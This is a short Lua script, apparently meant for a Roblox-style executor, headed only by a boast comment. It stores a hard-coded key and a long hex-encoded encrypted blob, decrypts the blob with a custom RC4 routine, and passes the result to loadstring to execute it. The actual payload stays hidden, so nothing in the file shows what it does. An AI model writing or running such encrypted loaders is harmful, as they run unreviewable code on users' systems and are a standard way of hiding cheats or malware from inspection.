--[[ ⚓ El Capitan on top ]]
local k="553679c2a8306cb939f905eb91669bf22b5b812458095531c69796f82bfcfbb9"
local d="373b4d667db7e20a4b74f13a156397dacd6894592f7de5384ecd7496b1af1b4020cae923c842207d1c16bc09b78e87149d1b843b077ab67f22ecb71d583f36d7d38cbdcef44c745e0ae42ab721d2d55b05883058ec686533f38bccb28d7d26647daeabc4cd4424de8dbed3cdb9f9152bff9e1c9d2e8428fb5e8fd6917b61180c7b45f263ad22773d9aaf61e83b305d16285ebb97a1ce243ec06d96c2e226e3fb8585607b0190475d308d200c70d09ecca4c43647f790456905b28824404a55f19aa0f0614e353f9734827296690b045c4a8979bc3a4597ee31bdfb9206b149bc22bde9f1abf1a9e8d7c664912016d129e9815262a751272ac1bd02ff011f8441f09f6719e3721eba2cdd73087a3d1b813685d229316c8b175afd9933cd57d3cde2169e7b5f2dfd3e25a84f5f8077c802fe6d4dd97e0f9e1da11890423bdcd6338963607652611778a2816520cd01f2f46d1724e9bd462e76c087af257dce7ff59fd78f4aa21f1c20d21c2409f5e941d4357220d9152886eaba5c5be73bb31ce538c4795e0adf5ba417a5cd8b32b0e579d27e2f7efdf0eeb854404d893871ee333c98028862354bea90d24588d97367e90d2dbf257ba6e6851fa3ee341ca3a3f7b2c4e06772db848402400e9b5f6ee28c70acdf76"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
